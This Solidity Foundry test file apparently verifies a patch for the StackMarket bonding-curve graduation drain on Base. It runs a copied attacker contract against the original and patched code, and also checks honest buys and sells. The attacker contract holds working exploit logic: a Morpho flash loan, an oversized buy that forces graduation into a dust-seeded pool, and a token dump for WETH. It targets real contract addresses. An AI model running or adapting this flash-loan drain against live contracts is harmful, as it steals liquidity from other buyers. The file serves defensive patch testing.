// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the StackMarket (Base, March 2025) graduation drain.
//
// The fix (patch/fix.diff): a bonding-curve buy fills at most the tokens left until
// GRADUATION_THRESHOLD (50% of supply) and refunds the rest of the net ETH. Graduation then
// always seeds the Uniswap V3 pool with the 2M tokens the design expects, instead of the
// dust a single oversized buy leaves behind. The refund no longer includes the buy fee
// (it is netAmount - ethUsed, not msg.value - ethUsed), so the capped path stays solvent.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-03-StackMarket_exp --match-path test/StackMarket_patch.sol -vv

address constant P_ATTACKER = 0x97d8170e04771826A31C4c9B81E9f9191a1C8613;
address constant P_MORPHO_BLUE = 0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb;
address constant P_WETH = 0x4200000000000000000000000000000000000006;
address constant P_STACK_MARKET = 0x555555555A4161c1C0bA310fc1c993086D3de042;
address constant P_BASE_SWAP_ROUTER = 0x2626664c2603336E57B271c5C0b26F421741e481;
address constant P_TARGET_ACCOUNT = 0x96a3a3d77ED4e089DE1De91ab612825Bf33d3490;
uint24 constant P_POOL_FEE = 500;

interface IStackMarketP {
    function getAccountToken(address account) external view returns (address);
    function getAccountPool(address account) external view returns (address);
    function isGraduated(address account) external view returns (bool);
    function ethLiquidity(address account) external view returns (uint256);
    function marketBalance(address account) external view returns (uint256);
    function getBondingCurveProgression(address account) external view returns (uint256);
    function calculateFees(uint256 tradeSize, address referrer) external pure returns (uint256, uint256, uint256);
    function buy(address account, uint256 minTokens, uint160 sqrtPriceLimitX96) external payable;
    function sell(address account, uint256 tokenAmount, uint256 minEth, uint160 sqrtPriceLimitX96) external;
}

interface IRouterP {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

/// The attack from test/StackMarket_exp.sol (StackMarketAttack), copied unchanged so it can
/// run against both versions.
contract StackMarketPatchAttacker {
    address private immutable owner;

    constructor() {
        owner = msg.sender;
    }

    receive() external payable {}

    function start(address account, uint256 amount) external {
        require(msg.sender == owner, "only owner");
        IERC20(P_WETH).approve(P_MORPHO_BLUE, type(uint256).max);
        IMorphoBuleFlashLoan(P_MORPHO_BLUE).flashLoan(P_WETH, amount, abi.encode(account));
        IERC20(P_WETH).transfer(owner, IERC20(P_WETH).balanceOf(address(this)));
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata data) external {
        require(msg.sender == P_MORPHO_BLUE, "only Morpho");
        address account = abi.decode(data, (address));

        address accountToken = IStackMarketP(P_STACK_MARKET).getAccountToken(account);
        IERC20(accountToken).approve(P_STACK_MARKET, type(uint256).max);

        IWETH(payable(P_WETH)).withdraw(assets);
        IStackMarketP(P_STACK_MARKET).buy{value: assets}(account, 1, 0);

        uint256 tokenBalance = IERC20(accountToken).balanceOf(address(this));
        IERC20(accountToken).approve(P_BASE_SWAP_ROUTER, type(uint256).max);
        IRouterP(P_BASE_SWAP_ROUTER).exactInputSingle(
            IRouterP.ExactInputSingleParams({
                tokenIn: accountToken,
                tokenOut: P_WETH,
                fee: P_POOL_FEE,
                recipient: address(this),
                amountIn: tokenBalance,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );

        if (address(this).balance > 0) {
            IWETH(payable(P_WETH)).deposit{value: address(this).balance}();
        }
    }
}

contract StackMarketPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x555555555a4161c1c0ba310fc1c993086d3de042.hex";
    uint256 constant FLASH_AMOUNT = 26.88 ether;
    uint256 constant GRADUATION_SUPPLY = 5_000_000 ether; // 50% of TOTAL_SUPPLY

    IStackMarketP constant SM = IStackMarketP(P_STACK_MARKET);
    address token;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8548", 27_309_556);
        token = SM.getAccountToken(P_TARGET_ACCOUNT);
        vm.label(P_STACK_MARKET, "StackMarket");
        vm.label(P_TARGET_ACCOUNT, "Target StackMarket Account");
        vm.label(token, "AccountToken");
        vm.label(P_WETH, "WETH");
        vm.label(P_MORPHO_BLUE, "Morpho Blue");
    }

    function _applyPatch() internal {
        vm.etch(P_STACK_MARKET, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (StackMarketPatchAttacker attack) {
        vm.prank(P_ATTACKER, P_ATTACKER);
        attack = new StackMarketPatchAttacker();
    }

    function _runAttack(StackMarketPatchAttacker attack) internal {
        vm.prank(P_ATTACKER, P_ATTACKER);
        attack.start(P_TARGET_ACCOUNT, FLASH_AMOUNT);
    }

    function _logPool(string memory tag) internal {
        address pool = SM.getAccountPool(P_TARGET_ACCOUNT);
        emit log_named_decimal_uint(string.concat(tag, ": pool account tokens"), IERC20(token).balanceOf(pool), 18);
        emit log_named_decimal_uint(string.concat(tag, ": pool WETH"), IERC20(P_WETH).balanceOf(pool), 18);
    }

    /// Control: on the original code one flash-funded buy runs the curve almost dry, graduation
    /// seeds the pool with ~220 tokens against all the curve's ETH, and the attacker dumps into it.
    function test_vulnerable_flashLoanDrainsGraduationEth() public {
        assertFalse(SM.isGraduated(P_TARGET_ACCOUNT), "not graduated before the attack");
        uint256 liqBefore = SM.ethLiquidity(P_TARGET_ACCOUNT);
        uint256 before = IERC20(P_WETH).balanceOf(P_ATTACKER);
        StackMarketPatchAttacker attack = _deployAttacker();
        _runAttack(attack);
        uint256 profit = IERC20(P_WETH).balanceOf(P_ATTACKER) - before;
        emit log_named_decimal_uint("vulnerable: curve ETH of earlier buyers", liqBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        _logPool("vulnerable");
        assertTrue(SM.isGraduated(P_TARGET_ACCOUNT), "the attack graduates the account");
        assertGt(profit, 0.5 ether, "attacker profits ~0.556 WETH");
        assertLt(IERC20(P_WETH).balanceOf(SM.getAccountPool(P_TARGET_ACCOUNT)), 0.01 ether, "pool WETH drained");
    }

    /// The patched contract: the same attack cannot repay the flash loan and reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 attackerBefore = IERC20(P_WETH).balanceOf(P_ATTACKER);
        uint256 liqBefore = SM.ethLiquidity(P_TARGET_ACCOUNT);
        uint256 smEthBefore = P_STACK_MARKET.balance;
        uint256 smTokensBefore = IERC20(token).balanceOf(P_STACK_MARKET);

        StackMarketPatchAttacker attack = _deployAttacker();
        vm.expectRevert(bytes("transferFrom reverted"));
        _runAttack(attack);

        assertEq(IERC20(P_WETH).balanceOf(P_ATTACKER), attackerBefore, "attacker gains nothing");
        assertEq(SM.ethLiquidity(P_TARGET_ACCOUNT), liqBefore, "curve ETH untouched");
        assertEq(P_STACK_MARKET.balance, smEthBefore, "StackMarket ETH untouched");
        assertEq(IERC20(token).balanceOf(P_STACK_MARKET), smTokensBefore, "StackMarket tokens untouched");
        assertFalse(SM.isGraduated(P_TARGET_ACCOUNT), "no graduation from the reverted attack");
        emit log_named_decimal_uint("patched: attacker WETH (unchanged)", IERC20(P_WETH).balanceOf(P_ATTACKER), 18);
    }

    /// Even with its own capital covering the flash-loan shortfall, the round trip loses money:
    /// the buy stops at the threshold, the pool is seeded with 2M tokens at the curve price,
    /// and dumping the bought tokens into it returns far less than they cost.
    function test_patched_roundTripLosesMoney() public {
        _applyPatch();
        uint256 seed = 10 ether;
        uint256 attackerBefore = IERC20(P_WETH).balanceOf(P_ATTACKER);
        StackMarketPatchAttacker attack = _deployAttacker();
        deal(P_WETH, address(attack), seed);
        _runAttack(attack);
        uint256 got = IERC20(P_WETH).balanceOf(P_ATTACKER) - attackerBefore;
        emit log_named_decimal_uint("patched: attacker seed", seed, 18);
        emit log_named_decimal_uint("patched: attacker gets back", got, 18);
        _logPool("patched");
        assertTrue(SM.isGraduated(P_TARGET_ACCOUNT), "the buy still graduates the account");
        assertLt(got, seed, "the round trip loses money");
    }

    /// An honest buy that crosses the threshold fills exactly up to it, is refunded the unused
    /// net ETH, graduates the account with a 2M-token pool, and leaves StackMarket solvent.
    function test_patched_graduatingBuyFillsToThresholdAndRefunds() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 value = 20 ether;
        vm.deal(alice, value);

        uint256 progression = SM.getBondingCurveProgression(P_TARGET_ACCOUNT);
        uint256 liqBefore = SM.ethLiquidity(P_TARGET_ACCOUNT);
        uint256 smEthBefore = P_STACK_MARKET.balance;
        (uint256 protocolFee, uint256 ownerFee,) = SM.calculateFees(value, address(0));

        vm.prank(alice);
        SM.buy{value: value}(P_TARGET_ACCOUNT, 1, 0);

        uint256 bought = IERC20(token).balanceOf(alice);
        uint256 spent = value - alice.balance;
        assertEq(bought, GRADUATION_SUPPLY - progression, "fills exactly up to the threshold");
        assertTrue(SM.isGraduated(P_TARGET_ACCOUNT), "graduates");
        address pool = SM.getAccountPool(P_TARGET_ACCOUNT);
        assertApproxEqRel(IERC20(token).balanceOf(pool), 2_000_000 ether, 1e15, "pool seeded with ~2M tokens");
        // StackMarket only paid out this account's curve ETH (into the pool); fees came from the buyer.
        assertEq(P_STACK_MARKET.balance, smEthBefore - liqBefore, "StackMarket stays solvent");
        assertGt(spent, protocolFee + ownerFee, "buyer paid fees plus the curve cost");
        assertLt(spent, value / 2, "unused ETH refunded");
        emit log_named_decimal_uint("honest: tokens bought", bought, 18);
        emit log_named_decimal_uint("honest: ETH spent (curve + fee)", spent, 18);
        emit log_named_decimal_uint("honest: ETH refunded", alice.balance, 18);
        _logPool("honest");
    }

    /// Ordinary curve trading below the threshold is unchanged: a small buy and a sell back.
    function test_patched_smallBuyAndSellStillWork() public {
        _applyPatch();
        address bob = makeAddr("bob");
        vm.deal(bob, 1 ether);
        uint256 liqBefore = SM.ethLiquidity(P_TARGET_ACCOUNT);

        vm.prank(bob);
        SM.buy{value: 0.5 ether}(P_TARGET_ACCOUNT, 1, 0);
        uint256 bought = IERC20(token).balanceOf(bob);
        assertGt(bought, 0, "tokens received");
        assertEq(bob.balance, 0.5 ether, "no refund below the threshold");
        assertEq(SM.ethLiquidity(P_TARGET_ACCOUNT), liqBefore + 0.49 ether, "net ETH added to the curve");
        assertFalse(SM.isGraduated(P_TARGET_ACCOUNT), "still on the curve");

        vm.startPrank(bob);
        IERC20(token).approve(P_STACK_MARKET, bought);
        SM.sell(P_TARGET_ACCOUNT, bought, 0, 0);
        vm.stopPrank();
        assertEq(IERC20(token).balanceOf(bob), 0, "tokens sold back");
        assertGt(bob.balance, 0.95 ether, "sale proceeds received");
    }
}
